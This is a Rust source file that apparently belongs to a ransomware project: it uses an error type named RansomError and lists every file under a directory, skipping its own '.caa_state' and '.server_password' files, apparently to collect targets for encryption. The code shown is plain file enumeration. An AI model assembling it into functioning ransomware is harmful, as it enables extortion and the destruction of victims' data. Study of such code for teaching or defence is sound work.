use crate::error::RansomError;
use std::path::{Path, PathBuf};
use walkdir::WalkDir;

pub const STATE_FILE: &str = ".caa_state";
pub const SERVER_PASSWORD_FILE: &str = ".server_password";

pub fn list_files_recursive(root: &Path) -> Result<Vec<PathBuf>, RansomError> {
    let mut out = Vec::new();

    for entry in WalkDir::new(root).follow_links(false).into_iter() {
        let entry = entry
            .map_err(|e| RansomError::InvalidState(format!("WalkDir error: {e}")))?;
        let p = entry.path();

        if !entry.file_type().is_file() {
            continue;
        }

        // Ignore state / password files anywhere in the tree
        let name = p.file_name().and_then(|n| n.to_str()).unwrap_or("");
        if name == STATE_FILE || name == SERVER_PASSWORD_FILE {
            continue;
        }

        out.push(p.to_path_buf());
    }

    Ok(out)
}